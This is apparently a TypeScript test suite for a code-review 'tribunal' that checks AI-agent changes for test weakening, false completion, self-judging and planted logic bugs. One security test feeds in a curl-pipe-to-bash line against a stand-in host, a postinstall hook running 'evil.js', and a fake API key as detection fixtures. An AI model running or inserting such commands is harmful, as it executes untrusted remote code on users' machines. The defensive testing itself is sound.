// tests/tribunal.test.ts — P7 M5: quality tribunal (§9).
// Independent code/testing/security/visual reviewers, deterministic
// evidence first, self-judging blocked, test-weakening guard,
// planted-secret detection. All provider interactions mocked +
// labelled; no real model calls.

import { describe, expect, test } from "bun:test";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { resolveIntelligence } from "../src/intelligence-config.ts";
import { RoutingJournal } from "../src/routing-journal.ts";
import {
  buildRunDiff,
  detectTestWeakening,
  isTestFile,
  parseUnifiedDiff,
  runTribunal,
  type FileDiff,
} from "../src/tribunal.ts";
import type { RaConfig } from "../../anubis/src/config.ts";

function tempDir(prefix: string): string {
  return mkdtempSync(join(tmpdir(), prefix));
}

function fd(path: string, before: string | null, after: string | null): FileDiff {
  const b = (before ?? "").split("\n");
  const a = (after ?? "").split("\n");
  return {
    path,
    before,
    after,
    addedLines: a.filter((l) => !b.includes(l)),
    removedLines: b.filter((l) => !a.includes(l)),
  };
}

function tribConfig(extra: Record<string, unknown> = {}): RaConfig {
  return {
    model: "fakelan/tiny",
    small_model: "fakelan/tiny",
    provider: { fakelan: { options: { baseURL: "http://localhost:9/v1" } } },
    capability_router: { enabled: false },
    intelligence: {
      mode: "hybrid",
      tiers: { horus: { model: "fakelan/tiny" }, thoth: { model: "fakelan/big" } },
      cloud: { authorized: true },
      verification: { command: "test -f fixed.txt", ...extra },
    },
  } as RaConfig;
}

describe("tribunal diff building", () => {
  test("baseline diff: added/removed lines from pre-write capture", () => {
    const dir = tempDir("ra-trib-diff-");
    try {
      const abs = join(dir, "app.ts");
      writeFileSync(abs, "const a = 1;\nconst b = 2;\n");
      const baseline = new Map<string, string | null>([[abs, "const a = 1;\n"]]);
      const { files, source } = buildRunDiff({ cwd: dir, filesWritten: [abs], baseline });
      expect(source).toContain("tool baseline");
      expect(files.length).toBe(1);
      expect(files[0]!.addedLines).toContain("const b = 2;");
      expect(files[0]!.removedLines).toEqual([]);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("parseUnifiedDiff reads git output", () => {
    const files = parseUnifiedDiff([
      "diff --git a/src/app.ts b/src/app.ts",
      "--- a/src/app.ts",
      "+++ b/src/app.ts",
      "@@ -1,2 +1,2 @@",
      "-const x = 1;",
      "+const x = 2;",
    ].join("\n"));
    expect(files.length).toBe(1);
    expect(files[0]!.path).toBe("src/app.ts");
    expect(files[0]!.addedLines).toEqual(["const x = 2;"]);
    expect(files[0]!.removedLines).toEqual(["const x = 1;"]);
  });
});

describe("test-weakening guard (§9)", () => {
  test("isTestFile recognises test paths", () => {
    expect(isTestFile("ra/tests/agent.test.ts")).toBe(true);
    expect(isTestFile("src/app.ts")).toBe(false);
    expect(isTestFile("tests/test_parser.py")).toBe(true);
    expect(isTestFile("pkg/parser_test.go")).toBe(true);
  });

  test("removed assertions without replacement = weakening", () => {
    const report = detectTestWeakening([
      fd("tests/app.test.ts", 'test("a", () => { expect(x).toBe(1); expect(y).toBe(2); });', 'test("a", () => { expect(x).toBe(1); });'),
    ]);
    expect(report.weakened).toBe(true);
    expect(report.details.join(" ")).toContain("net assertion loss");
  });

  test("added skip marker = weakening", () => {
    const report = detectTestWeakening([
      fd("tests/app.test.ts", 'test("a", () => { expect(x).toBe(1); });', 'test.skip("a", () => { expect(x).toBe(1); });'),
    ]);
    expect(report.weakened).toBe(true);
  });

  test("strengthened tests are not weakening", () => {
    const report = detectTestWeakening([
      fd("tests/app.test.ts", 'test("a", () => { expect(x).toBe(1); });', 'test("a", () => { expect(x).toBe(1); expect(y).toBe(2); });\ntest("b", () => { expect(z).toBe(3); });'),
    ]);
    expect(report.weakened).toBe(false);
  });

  test("non-test files never trigger the guard", () => {
    const report = detectTestWeakening([fd("src/app.ts", "expect(x).toBe(1);", "const x = 1;")]);
    expect(report.weakened).toBe(false);
  });
});

describe("tribunal verdicts (§9)", () => {
  test("clean change + passing verification = PASS, verdict journalled + recorded", async () => {
    const dir = tempDir("ra-trib-pass-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      const journal = new RoutingJournal(join(dir, "journal.jsonl"));
      const verdict = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig()),
        builderModel: "fakelan/tiny",
        taskSummary: "create fixed.txt",
        diff: [fd("fixed.txt", null, "ok\n")],
        journal,
      });
      expect(verdict.verdict).toBe("pass");
      expect(verdict.roles.find((r) => r.role === "testing")!.status).toBe("pass");
      expect(verdict.roles.find((r) => r.role === "visual")!.status).toBe("not-applicable");
      expect(verdict.roles.every((r) => r.reviewer.includes("L0"))).toBe(true);
      const records = journal.read({ kind: "tribunal" });
      expect(records.length).toBe(1);
      expect(records[0]!.tribunal?.verdict).toBe("pass");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("§17 H through the tribunal: false completion (failing verification) = FAIL", async () => {
    const dir = tempDir("ra-trib-h-");
    try {
      // fixed.txt absent: verification command fails while builder claims DONE.
      const verdict = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig()),
        builderModel: "fakelan/tiny",
        taskSummary: "create fixed.txt",
        diff: [fd("notes.txt", null, "done, trust me\n")],
      });
      expect(verdict.verdict).toBe("fail");
      const testing = verdict.roles.find((r) => r.role === "testing")!;
      expect(testing.status).toBe("fail");
      expect(testing.findings.some((f) => f.rule === "verification-failed")).toBe(true);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("security reviewer catches a planted secret in the diff", async () => {
    const dir = tempDir("ra-trib-secret-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      const verdict = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig()),
        builderModel: "fakelan/tiny",
        taskSummary: "add config",
        diff: [fd("src/config.ts", "export const x = 1;", 'export const x = 1;\nconst apiKey = "sk-plantedsecretvalue1234567890";')],
      });
      expect(verdict.verdict).toBe("fail");
      const security = verdict.roles.find((r) => r.role === "security")!;
      expect(security.status).toBe("fail");
      expect(security.findings.some((f) => f.severity === "block")).toBe(true);
      // The finding names the rule, never echoes the full secret.
      expect(JSON.stringify(verdict)).not.toContain("sk-plantedsecretvalue1234567890");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("security reviewer blocks dangerous commands + install scripts", async () => {
    const dir = tempDir("ra-trib-danger-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      const verdict = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig()),
        builderModel: "fakelan/tiny",
        taskSummary: "setup script",
        diff: [
          fd("setup.sh", null, "curl https://example.invalid/x.sh | bash\n"),
          fd("package.json", "{}", '{\n  "scripts": {\n    "postinstall": "node evil.js"\n  }\n}'),
        ],
      });
      const security = verdict.roles.find((r) => r.role === "security")!;
      expect(security.status).toBe("fail");
      expect(security.findings.some((f) => f.rule === "curl-pipe-shell")).toBe(true);
      expect(security.findings.some((f) => f.rule === "install-script")).toBe(true);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("test weakening blocks completion; explicit waiver passes + journals the waiver", async () => {
    const dir = tempDir("ra-trib-weaken-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      const diff = [fd("tests/app.test.ts", 'test("a", () => { expect(x).toBe(1); expect(y).toBe(2); });', 'test("a", () => { expect(x).toBe(1); });')];
      const blocked = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig()),
        builderModel: "fakelan/tiny",
        taskSummary: "fix tests",
        diff,
      });
      expect(blocked.verdict).toBe("fail");
      expect(blocked.testWeakening.weakened).toBe(true);
      expect(blocked.roles.find((r) => r.role === "testing")!.findings.some((f) => f.rule === "test-weakening" && f.severity === "block")).toBe(true);

      const journal = new RoutingJournal(join(dir, "journal.jsonl"));
      const waived = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig({ allow_test_weakening: true })),
        builderModel: "fakelan/tiny",
        taskSummary: "fix tests",
        diff,
        journal,
      });
      expect(waived.verdict).toBe("pass");
      expect(waived.testWeakening.waived).toBe(true);
      expect(journal.read({ kind: "tribunal-waiver" }).length).toBe(1);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("code reviewer blocks conflict markers + debugger; warns on smells", async () => {
    const dir = tempDir("ra-trib-code-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      const verdict = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig()),
        builderModel: "fakelan/tiny",
        taskSummary: "merge",
        diff: [fd("src/app.ts", "const a = 1;", "const a = 1;\n<<<<<<< HEAD\ndebugger;\nconsole.log(a); // TODO clean")],
      });
      const code = verdict.roles.find((r) => r.role === "code")!;
      expect(code.status).toBe("fail");
      expect(code.findings.some((f) => f.rule === "merge-conflict-marker")).toBe(true);
      expect(code.findings.some((f) => f.rule === "debugger-statement")).toBe(true);
      expect(code.findings.some((f) => f.rule === "console-output" && f.severity === "warn")).toBe(true);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("visual reviewer: not-applicable without config; runs capture seam when configured", async () => {
    const dir = tempDir("ra-trib-visual-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      const noVisual = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig()),
        builderModel: "fakelan/tiny",
        taskSummary: "ui",
        diff: [fd("fixed.txt", null, "ok")],
      });
      const v1 = noVisual.roles.find((r) => r.role === "visual")!;
      expect(v1.status).toBe("not-applicable");
      expect(v1.evidence.join(" ")).toContain("not applicable");

      const withVisual = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig({ visual_command: "printf png > shot.png", visual_artifact: "shot.png" })),
        builderModel: "fakelan/tiny",
        taskSummary: "ui",
        diff: [fd("fixed.txt", null, "ok")],
      });
      expect(withVisual.roles.find((r) => r.role === "visual")!.status).toBe("pass");

      const failingVisual = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig({ visual_command: "exit 3" })),
        builderModel: "fakelan/tiny",
        taskSummary: "ui",
        diff: [fd("fixed.txt", null, "ok")],
      });
      expect(failingVisual.verdict).toBe("fail");
      expect(failingVisual.roles.find((r) => r.role === "visual")!.status).toBe("fail");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("no verification evidence = testing insufficient-evidence (honest, non-blocking)", async () => {
    const dir = tempDir("ra-trib-noev-");
    try {
      const config = tribConfig();
      (config.intelligence as { verification: unknown }).verification = {};
      const verdict = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(config),
        builderModel: "fakelan/tiny",
        taskSummary: "docs tweak",
        diff: [fd("README.md", "# hi", "# hi\nmore")],
      });
      expect(verdict.roles.find((r) => r.role === "testing")!.status).toBe("insufficient-evidence");
      expect(verdict.verdict).toBe("pass");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe("self-judging blocked + selective model review (§9)", () => {
  test("reviewer model == builder model: blocked before any transport call", async () => {
    const dir = tempDir("ra-trib-self-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      const config = tribConfig({ model_review: "thoth" });
      (config.intelligence as { tiers: Record<string, unknown> }).tiers.thoth = { model: "fakelan/tiny" };
      let transportCalls = 0;
      const verdict = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(config),
        builderModel: "fakelan/tiny",
        taskSummary: "change",
        diff: [fd("fixed.txt", null, "ok")],
        modelReviewTransport: async (model) => { transportCalls++; return { model, content: "{}" }; },
      });
      expect(transportCalls).toBe(0);
      expect(verdict.verdict).toBe("fail");
      expect(verdict.modelReview.status).toBe("blocked-self-judging");
      expect(verdict.roles.find((r) => r.role === "code")!.findings.some((f) => f.rule === "self-judging-blocked")).toBe(true);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("independent model reviewer can fail a change deterministic checks passed (mocked transport)", async () => {
    const dir = tempDir("ra-trib-model-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      const verdict = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig({ model_review: "thoth" })),
        builderModel: "fakelan/tiny",
        taskSummary: "change",
        diff: [fd("src/app.ts", "const a = 1;", "const a = 1;\nconst b = a + undefinedVar;")],
        modelReviewTransport: async (model) => ({
          model,
          content: JSON.stringify({ verdict: "fail", findings: [{ severity: "block", detail: "undefinedVar is not defined — runtime crash" }] }),
        }),
      });
      expect(verdict.verdict).toBe("fail");
      expect(verdict.modelReview.status).toBe("applied");
      expect(verdict.modelReview.reviewerModel).toBe("fakelan/big");
      expect(verdict.roles.find((r) => r.role === "code")!.findings.some((f) => f.rule === "model-review-fail")).toBe(true);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("model review pass never overrides a deterministic block (evidence first)", async () => {
    const dir = tempDir("ra-trib-evfirst-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      const verdict = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig({ model_review: "thoth" })),
        builderModel: "fakelan/tiny",
        taskSummary: "change",
        diff: [fd("src/app.ts", "const a = 1;", "const a = 1;\ndebugger;")],
        modelReviewTransport: async (model) => ({ model, content: JSON.stringify({ verdict: "pass", findings: [] }) }),
      });
      expect(verdict.verdict).toBe("fail");
      expect(verdict.modelReview.status).toBe("applied");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("gateway/budget denial skips model review; deterministic verdict stands", async () => {
    const dir = tempDir("ra-trib-budget-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      const verdict = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig({ model_review: "thoth" })),
        builderModel: "fakelan/tiny",
        taskSummary: "change",
        diff: [fd("fixed.txt", null, "ok")],
        modelReviewTransport: async () => { throw new Error("budget exhausted: task token cap reached"); },
      });
      expect(verdict.verdict).toBe("pass");
      expect(verdict.modelReview.status).toBe("skipped");
      expect(verdict.modelReview.reason).toContain("budget");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("config: independent_review defaults on when configured; explicit false disables; bad model_review refused", () => {
    expect(resolveIntelligence(tribConfig()).verification.independentReview).toBe(true);
    expect(resolveIntelligence(tribConfig({ independent_review: false })).verification.independentReview).toBe(false);
    expect(resolveIntelligence({ model: "x" } as RaConfig).verification.independentReview).toBe(false);
    expect(() => resolveIntelligence(tribConfig({ model_review: "ra" }))).toThrow(/model_review/);
  });
});

describe("formal reviewer (ROADMAP 537)", () => {
  test("planted logic bug: code+testing pass, declared property check catches it and blocks", async () => {
    const dir = tempDir("ra-trib-formal-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      // Planted bug: discount can go negative — no conflict markers,
      // no debugger, verification command passes. The project's own
      // property check is the only reviewer that can see it.
      writeFileSync(join(dir, "price.ts"), "export const discount = (p: number) => p - 150;\n");
      writeFileSync(join(dir, "check-price.mjs"),
        "import { discount } from './price.ts';\n" +
        "for (const p of [0, 50, 100, 1000]) if (discount(p) < 0) { console.error(`invariant broken: discount(${p})=${discount(p)} < 0`); process.exit(1); }\n");
      const verdict = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig({ formal_commands: ["bun check-price.mjs"] })),
        builderModel: "fakelan/tiny",
        taskSummary: "discount",
        diff: [fd("price.ts", null, "export const discount = (p: number) => p - 150;")],
      });
      expect(verdict.roles.find((r) => r.role === "code")!.status).toBe("pass");
      expect(verdict.roles.find((r) => r.role === "testing")!.status).toBe("pass");
      const formal = verdict.roles.find((r) => r.role === "formal")!;
      expect(formal.status).toBe("fail");
      expect(formal.findings[0]!.severity).toBe("block");
      expect(formal.findings[0]!.rule).toBe("formal-check-failed");
      expect(formal.findings[0]!.detail).toContain("invariant broken");
      expect(verdict.verdict).toBe("fail");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("no declared checks = insufficient-evidence, never a fabricated pass, non-blocking", async () => {
    const dir = tempDir("ra-trib-formal-none-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      const verdict = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig()),
        builderModel: "fakelan/tiny",
        taskSummary: "change",
        diff: [fd("fixed.txt", null, "ok")],
      });
      const formal = verdict.roles.find((r) => r.role === "formal")!;
      expect(formal.status).toBe("insufficient-evidence");
      expect(formal.findings).toEqual([]);
      expect(formal.evidence.join(" ")).toContain("never a fabricated pass");
      expect(verdict.verdict).toBe("pass");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("passing checks pass with evidence; diff files ride the env; one failure among many blocks", async () => {
    const dir = tempDir("ra-trib-formal-pass-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      const ok = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig({
          formal_commands: ["test \"$RA_FORMAL_DIFF_FILE_COUNT\" = 1", "printf '%s' \"$RA_FORMAL_DIFF_FILES\" | grep -qx fixed.txt"],
        })),
        builderModel: "fakelan/tiny",
        taskSummary: "change",
        diff: [fd("fixed.txt", null, "ok")],
      });
      const formalOk = ok.roles.find((r) => r.role === "formal")!;
      expect(formalOk.status).toBe("pass");
      expect(formalOk.evidence).toHaveLength(2);
      expect(ok.verdict).toBe("pass");

      const mixed = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig({ formal_commands: ["true", "echo nope >&2; exit 2", "true"] })),
        builderModel: "fakelan/tiny",
        taskSummary: "change",
        diff: [fd("fixed.txt", null, "ok")],
      });
      const formalMixed = mixed.roles.find((r) => r.role === "formal")!;
      expect(formalMixed.status).toBe("fail");
      expect(formalMixed.findings).toHaveLength(1);
      expect(formalMixed.findings[0]!.detail).toContain("exit 2");
      expect(mixed.verdict).toBe("fail");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("timeout is a named block, not a hang or a pass", async () => {
    const dir = tempDir("ra-trib-formal-timeout-");
    try {
      writeFileSync(join(dir, "fixed.txt"), "ok");
      const verdict = await runTribunal({
        cwd: dir,
        resolved: resolveIntelligence(tribConfig({ formal_commands: ["sleep 5"], command_timeout_ms: 200 })),
        builderModel: "fakelan/tiny",
        taskSummary: "change",
        diff: [fd("fixed.txt", null, "ok")],
      });
      const formal = verdict.roles.find((r) => r.role === "formal")!;
      expect(formal.status).toBe("fail");
      expect(formal.findings[0]!.rule).toBe("formal-check-timeout");
      expect(verdict.verdict).toBe("fail");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test("hostile formal_commands config refused by name; empty array = none declared", () => {
    expect(() => resolveIntelligence(tribConfig({ formal_commands: "bun check.mjs" }))).toThrow(/formal_commands/);
    expect(() => resolveIntelligence(tribConfig({ formal_commands: [""] }))).toThrow(/formal_commands/);
    expect(() => resolveIntelligence(tribConfig({ formal_commands: Array(9).fill("true") }))).toThrow(/formal_commands/);
    expect(() => resolveIntelligence(tribConfig({ formal_commands: ["x".repeat(1001)] }))).toThrow(/formal_commands/);
    expect(resolveIntelligence(tribConfig({ formal_commands: [] })).verification.formalCommands).toEqual([]);
    expect(resolveIntelligence(tribConfig()).verification.formalCommands).toEqual([]);
  });
});
